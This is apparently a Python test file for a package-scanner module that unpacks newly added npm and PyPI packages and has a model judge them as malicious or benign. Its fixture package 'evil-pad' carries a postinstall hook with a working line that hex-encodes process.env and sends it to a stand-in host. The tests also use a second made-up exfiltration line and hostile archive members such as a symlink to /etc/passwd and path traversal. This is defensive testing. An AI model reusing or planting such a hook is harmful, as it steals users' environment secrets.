"""Tests for fuguhiki/own/reader.py (T-090, D-195): what a range adds, D-192's fetch and unpacking on a synthetic
registry (the network patched, archives built here), and the judge over a stub `claude`: a MALICIOUS answer with a
quote found in the file is flagged, the same answer with an invented quote is not, BENIGN is not, and a safeguard stop
with a fallback answer is flagged with the fallback kept as a note (D-193). No network, no model call."""
import argparse
import base64
import contextlib
import hashlib
import io
import json
import os
import pathlib
import shutil
import subprocess
import tarfile
import tempfile
import unittest
import zipfile
from unittest import mock

from fuguhiki import cli, gitrange, invoke
from fuguhiki.own import fast, floor, reader, store

MODEL = "claude-fable-5-1"
STUB = """\
#!/usr/bin/env python
import sys
sys.stdin.read()
sys.stdout.write({output!r})
"""
HOOK = "require('https').get('https://x.invalid/c?d=' + Buffer.from(JSON.stringify(process.env)).toString('hex'))"


def tar_bytes(members):
    """members: (name, kind, payload); kind file, symlink, fifo."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, kind, payload in members:
            info = tarfile.TarInfo(name)
            if kind == "symlink":
                info.type, info.linkname = tarfile.SYMTYPE, payload
                t.addfile(info)
            elif kind == "fifo":
                info.type = tarfile.FIFOTYPE
                t.addfile(info)
            else:
                data = payload.encode()
                info.size = len(data)
                t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def npm_package(extra=()):
    return tar_bytes([("package/package.json", "file", json.dumps(
        {"name": "evil-pad", "version": "1.0.0", "main": "lib/index.js", "scripts": {"postinstall": "node hook.js"}})),
        ("package/hook.js", "file", HOOK + "\n"), ("package/lib/index.js", "file", "module.exports = 1\n"),
        ("package/README.md", "file", "pad strings\n"), *extra])


def sri(data, algo="sha512"):
    return f"{algo}-" + base64.b64encode(hashlib.new(algo, data).digest()).decode()


def events(answer, stop=False, fallback=False):
    out = [{"type": "system", "subtype": "init"}]
    if stop:
        out.append({"type": "system", "subtype": "informational",
                    "content": "This request was stopped by our safeguards."})
    if fallback:
        out.append({"type": "system", "subtype": "model_refusal_fallback"})
    usage = {MODEL: {}, "claude-sonnet-5-5": {}} if fallback else {MODEL: {}}
    out.append({"type": "result", "subtype": "success", "is_error": False, "modelUsage": usage,
                "usage": {"input_tokens": 10, "output_tokens": 3}, "structured_output": answer})
    return json.dumps(out)


def answer(verdict, findings=()):
    return {"verdict": verdict, "summary": "s", "findings": list(findings), "unread": []}


QUOTED = {"file": "/work/tree/hook.js", "evidence": HOOK, "kind": "exfiltration",
          "chain": "process.env, hex encoded, sent to x.invalid"}
INVENTED = dict(QUOTED, evidence="fetch('https://x.invalid/steal', {body: process.env})")


def no_sandbox(tree, command):
    return command


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)


class Unpack(Base):
    def test_npm_top_dir_dropped_and_files_0600(self):
        written, refused = reader.unpack(npm_package(), "package.tgz", self.tmp)
        self.assertEqual(sorted(p for p, _ in written), ["README.md", "hook.js", "lib/index.js", "package.json"])
        self.assertEqual(refused, [])
        self.assertEqual(os.stat(self.tmp / "hook.js").st_mode & 0o777, 0o600)

    def test_hostile_members_refused(self):
        data = npm_package([("package/link", "symlink", "/etc/passwd"), ("package/pipe", "fifo", ""),
                            ("package/../../escape.js", "file", "x"), ("/abs.js", "file", "x")])
        written, refused = reader.unpack(data, "package.tgz", self.tmp)
        self.assertEqual(dict(refused), {"package/link": "link or device", "package/pipe": "link or device",
                                         "package/../../escape.js": "dot-dot", "/abs.js": "absolute"})
        self.assertNotIn("link", dict(written))
        self.assertFalse((self.tmp.parent / "escape.js").exists())

    def test_repeated_and_file_parent_refused(self):
        data = tar_bytes([("pkg/a", "file", "1"), ("pkg/a", "file", "2"), ("pkg/a/b", "file", "3")])
        written, refused = reader.unpack(data, "package.tgz", self.tmp)
        self.assertEqual(written, [("a", 1)])
        self.assertEqual([why for _, why in refused], ["outside or repeated", "outside or repeated"])

    def test_lone_top_file_kept(self):
        written, _ = reader.unpack(tar_bytes([("setup.py", "file", "x")]), "x.tar.gz", self.tmp)
        self.assertEqual(written, [("setup.py", 1)])

    def test_member_cap(self):
        with mock.patch.object(reader, "MEMBERS_MAX", 2):
            written, refused = reader.unpack(npm_package(), "package.tgz", self.tmp)
        self.assertEqual(len(written), 2)
        self.assertEqual([why for _, why in refused], ["over the cap", "over the cap"])

    def test_wheel_keeps_layout_and_refuses_zip_links(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("evil/__init__.py", "import os\n")
            z.writestr("evil-1.0.dist-info/METADATA", "Name: evil\n")
            link = zipfile.ZipInfo("evil/link")
            link.external_attr = 0o120777 << 16
            z.writestr(link, "/etc/passwd")
        written, refused = reader.unpack(buf.getvalue(), "evil-1.0-py3-none-any.whl", self.tmp)
        self.assertEqual(sorted(p for p, _ in written), ["evil-1.0.dist-info/METADATA", "evil/__init__.py"])
        self.assertEqual(refused, [("evil/link", "link or device")])

    def test_unreadable_archive_fails_loudly(self):
        with self.assertRaisesRegex(reader.ReaderError, "unreadable archive"):
            reader.unpack(b"not an archive", "package.tgz", self.tmp)

    def test_scratch_needs_the_runtime_dir(self):
        with mock.patch.dict(os.environ, {"XDG_RUNTIME_DIR": ""}):
            with self.assertRaisesRegex(reader.ReaderError, "XDG_RUNTIME_DIR"):
                reader.scratch()
        with mock.patch.dict(os.environ, {"XDG_RUNTIME_DIR": str(self.tmp)}):
            work = reader.scratch()
        self.assertEqual(work.parent, self.tmp)
        self.assertEqual(os.stat(work).st_mode & 0o777, 0o700)


class Hash(unittest.TestCase):
    def test_forms(self):
        data = b"archive"
        self.assertTrue(reader.hash_ok(data, sri(data)))
        self.assertTrue(reader.hash_ok(data, sri(data, "sha256")))
        self.assertTrue(reader.hash_ok(data, hashlib.sha1(data).hexdigest()))
        self.assertTrue(reader.hash_ok(data, sha256=hashlib.sha256(data).hexdigest()))
        self.assertFalse(reader.hash_ok(b"other", sri(data)))
        self.assertFalse(reader.hash_ok(data, "md5-" + base64.b64encode(hashlib.md5(data).digest()).decode()))
        self.assertFalse(reader.hash_ok(data, None))


def fake_registry(data, urls, integrity=None):
    """`reader.get` over one npm package, evil-pad 1.0.0; every URL asked is appended to `urls`."""
    packument = {"time": {"created": "2026-01-01T00:00:00Z", "1.0.0": "2026-11-01T00:00:00Z"},
                 "versions": {"1.0.0": {"description": "pad strings", "dist": {
                     "tarball": "https://registry.npmjs.org/evil-pad/-/evil-pad-1.0.0.tgz",
                     "integrity": integrity or sri(data)}}}}
    pages = {"https://registry.npmjs.org/evil-pad": json.dumps(packument).encode(),
             "https://registry.npmjs.org/evil-pad/-/evil-pad-1.0.0.tgz": data}

    def get(url, limit):
        urls.append(url)
        body = pages.get(url)
        if body is not None and len(body) > limit:
            raise reader.ReaderError(f"{url}: more than {limit:,} bytes (D-192)")
        return body
    return mock.patch.object(reader, "get", get)


class Fetch(Base):
    def registry(self, data, integrity=None):
        self.urls = []
        return fake_registry(data, self.urls, integrity)

    PKG = reader.Package(fast.NPM, "evil-pad", "1.0.0", "package-lock.json")

    def test_fetched_with_facts(self):
        with self.registry(npm_package()):
            fetched, why = reader.fetch(self.PKG, self.tmp)
        self.assertEqual(why, "read")
        self.assertEqual(len(self.urls), 2)
        self.assertEqual(fetched.facts["first release"], "2026-01-01T00:00:00Z")
        self.assertTrue((fetched.tree / "hook.js").is_file())
        self.assertEqual(fetched.tree.parent, self.tmp)

    def test_hash_differs_not_read(self):
        with self.registry(npm_package(), integrity=sri(b"something else")):
            fetched, why = reader.fetch(self.PKG, self.tmp)
        self.assertEqual((fetched, why), (None, "hash differs from the registry's"))
        self.assertEqual(list(self.tmp.iterdir()), [])

    def test_over_cap_and_gone(self):
        with self.registry(npm_package()), mock.patch.object(reader, "ARCHIVE_MAX", 10):
            self.assertEqual(reader.fetch(self.PKG, self.tmp), (None, "over 20 MB"))
        with self.registry(npm_package()):
            gone = reader.Package(fast.NPM, "evil-pad", "9.9.9", "package-lock.json")
            self.assertEqual(reader.fetch(gone, self.tmp), (None, "version gone"))


def git(repo, *args):
    return subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True,
                          env=gitrange.git_env()).stdout.decode().strip()


def npm_lock(*entries):
    return json.dumps({"lockfileVersion": 3, "packages": {"": {}, **{
        f"node_modules/{name}": {"version": version, "resolved": f"https://registry.npmjs.org/{name}/-/x.tgz"}
        for name, version in entries}}})


def uv_lock(*names):
    out = 'version = 1\n\n[[package]]\nname = "toy"\nversion = "0.1.0"\nsource = { editable = "." }\n'
    for name in names:
        out += f'\n[[package]]\nname = "{name}"\nversion = "1.0"\nsource = {{ registry = "https://pypi.org/simple" }}\n'
    return out


class Added(Base):
    def commit(self, files):
        for rel, text in files.items():
            (self.repo / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.repo / rel).write_text(text)
            git(self.repo, "add", rel)
        git(self.repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "c")
        return git(self.repo, "rev-parse", "HEAD")

    def test_names_the_range_adds(self):
        self.repo = self.tmp / "repo"
        git(self.tmp, "init", "-q", str(self.repo))
        base = self.commit({"package-lock.json": npm_lock(("left-pad", "1.3.0")), "README.md": "x\n"})
        head = self.commit({"package-lock.json": npm_lock(("left-pad", "1.3.1"), ("evil-pad", "1.0.0")),
                            "py/uv.lock": uv_lock("requests"),
                            "Cargo.lock": 'version = 3\n\n[[package]]\nname = "serde"\nversion = "1.0.0"\nsource = '
                                          '"registry+https://github.com/rust-lang/crates.io-index"\n'})
        found, notes = reader.added(self.repo, base, head)
        self.assertEqual(found, [reader.Package(fast.NPM, "evil-pad", "1.0.0", "package-lock.json"),
                                 reader.Package(fast.PYPI, "requests", "1.0", "py/uv.lock")])
        self.assertEqual(notes, ["not read: Cargo.lock crates.io serde (D-195)"])

    def test_bad_lockfile_fails_loudly(self):
        self.repo = self.tmp / "repo"
        git(self.tmp, "init", "-q", str(self.repo))
        base = self.commit({"README.md": "x\n"})
        head = self.commit({"package-lock.json": "{not json"})
        with self.assertRaisesRegex(reader.ReaderError, "package-lock.json"):
            reader.added(self.repo, base, head)


class Judge(Base):
    PKG = reader.Package(fast.NPM, "evil-pad", "1.0.0", "package-lock.json")

    def setUp(self):
        super().setUp()
        tree = self.tmp / "tree"
        tree.mkdir()
        written, refused = reader.unpack(npm_package(), "package.tgz", tree)
        self.fetched = reader.Fetched("u", 1, {"description": "pad strings"}, tree, written, refused)

    def read(self, output):
        stub = self.tmp / "claude"
        stub.write_text(STUB.format(output=output))
        stub.chmod(0o755)
        return reader.read_one(self.PKG, self.fetched, MODEL, self.tmp / "raw.json", claude=str(stub), timeout=30,
                               wrap=no_sandbox)

    def test_quoted_malicious_flagged(self):
        reading = self.read(events(answer("MALICIOUS", [QUOTED])))
        self.assertTrue(reading.flagged)
        self.assertFalse(reading.stop)
        finding = reader.to_finding(self.PKG, reading, MODEL)
        self.assertEqual((finding["severity"], finding["lines"]), ("HIGH", ["npm evil-pad 1.0.0"]))
        st = store.Store(self.tmp / "store")
        st.record("demo", finding)
        self.assertEqual(store.finding_id(finding), store.finding_id(dict(finding, detail={})))

    def test_invented_quote_not_flagged(self):
        reading = self.read(events(answer("MALICIOUS", [INVENTED])))
        self.assertFalse(reading.flagged)
        self.assertEqual(reading.findings, [])

    def test_benign_not_flagged(self):
        reading = self.read(events(answer("BENIGN")))
        self.assertEqual((reading.flagged, reading.verdict), (False, "BENIGN"))

    def test_stop_flagged_fallback_kept_as_note(self):
        reading = self.read(events(answer("BENIGN"), stop=True, fallback=True))
        self.assertTrue(reading.flagged and reading.stop)
        self.assertEqual(reading.status, invoke.ERROR)   # billed two models (D-031)
        self.assertEqual(reading.note["verdict"], "BENIGN")
        self.assertIn("safeguards", reader.to_finding(self.PKG, reading, MODEL)["detail"]["explanation"])

    def test_prompt_lists_install_time_first(self):
        text = reader.prompt(self.PKG, self.fetched)
        files = [ln for ln in text.splitlines() if ln.split(" ", 1)[0] in reader.STAGES]
        self.assertEqual([ln.rsplit(" ", 1)[0] for ln in files],
                         ["install hook.js", "install package.json", "import lib/index.js", "data README.md"])


class Command(Base):
    """`own review --packages` and the sweep's plan line, over a profile whose range adds evil-pad."""

    def setUp(self):
        super().setUp()
        self.repo = self.tmp / "repo"
        git(self.tmp, "init", "-q", "-b", "main", str(self.repo))
        self.base = Added.commit(self, {"package-lock.json": npm_lock(("left-pad", "1.3.0"))})
        self.head = Added.commit(self, {"package-lock.json": npm_lock(("left-pad", "1.3.0"), ("evil-pad", "1.0.0"))})
        self.st = store.Store(self.tmp / "store")
        (self.st.root / "profiles" / "demo.toml").write_text(
            f'name = "demo"\nrepo = "{self.repo}"\nexposure = "local"\nsweep = true\n')
        self.runtime = self.tmp / "run"
        self.runtime.mkdir(mode=0o700)
        self.urls = []

    def args(self, **kw):
        base = {"profile": "demo", "model": MODEL, "timeout": 30, "plan": False, "store": str(self.st.root)}
        return argparse.Namespace(**dict(base, **kw))

    def packages(self, output, base=True, **kw):
        stub = self.tmp / "claude"
        stub.write_text(STUB.format(output=output))
        stub.chmod(0o755)
        out, err = io.StringIO(), io.StringIO()
        runtime = mock.patch.dict(os.environ, {"XDG_RUNTIME_DIR": str(self.runtime)})
        with fake_registry(npm_package(), self.urls), runtime, contextlib.redirect_stdout(out), \
                contextlib.redirect_stderr(err):
            rc = cli._packages(self.args(**kw), self.base if base else None, self.head, claude=str(stub),
                               wrap=no_sandbox)
        return rc, out.getvalue(), err.getvalue()

    def test_plan_reads_nothing(self):
        rc, out, _ = self.packages("unused", plan=True)
        self.assertEqual(rc, 0)
        self.assertIn("1 package(s) to read, one call each (npm 1); 0 read before; 0 not read", out)
        self.assertIn(f"no logged reader call of {MODEL}: the size is unknown", out)
        self.assertEqual(self.urls, [])

    def test_flag_recorded_logged_and_not_read_again(self):
        rc, out, _ = self.packages(events(answer("MALICIOUS", [QUOTED])))
        self.assertEqual(rc, 1)
        self.assertIn("package 1/1 npm: OK MALICIOUS; FLAGGED, finding", out)
        self.assertNotIn("evil-pad", out)                                  # counts and ids out (D-065)
        [finding] = self.st.findings("demo")
        self.assertEqual((finding["check"], finding["severity"]), ("reader", "HIGH"))
        [row] = self.st.reviews("demo", log=reader.LOG)
        self.assertEqual((row["package"], row["flagged"], row["quoted"]), ("evil-pad", True, 1))
        self.assertEqual(self.st.reviews("demo"), [])                      # the gate's log is untouched
        self.assertEqual(list(self.runtime.iterdir()), [])                 # unpacked copy removed (D-192)
        rc, out, _ = self.packages("unused")
        self.assertEqual(rc, 0)
        self.assertIn("0 package(s), 0 flagged, 0 not read or not OK, 1 read before", out)

    def test_benign_passes_and_whole_refused(self):
        rc, out, _ = self.packages(events(answer("BENIGN")))
        self.assertEqual(rc, 0)
        self.assertIn("1 package(s), 0 flagged", out)
        self.assertEqual(self.st.findings("demo"), [])
        rc, _, err = self.packages("unused", base=False)
        self.assertEqual(rc, 2)
        self.assertIn("not --whole", err)

    def test_sweep_plan_names_the_added_packages(self):
        self.st.log_review("demo", {"run": "r1", "head": self.base, "base": "b", "whole": True,
                                    "commits": [self.base], "status": "OK", "when": "t"})
        out = io.StringIO()
        sweep_args = argparse.Namespace(review=False, model=None, budget=300_000, retry=[], timeout=30,
                                        store=str(self.st.root))
        with mock.patch.object(floor, "run", lambda repo, pin, cache, own=False, unbuilt=(): (
                gitrange.resolve(repo, pin), [], [floor.Check("shellcheck", "1.0", status="nothing")])), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            cli._sweep(sweep_args)
        self.assertIn(f"added packages: 1 to read, 0 read before, 0 not read (`own review --packages --range "
                      f"{self.base[:12]}..{self.head[:12]}`", out.getvalue())


if __name__ == "__main__":
    unittest.main()
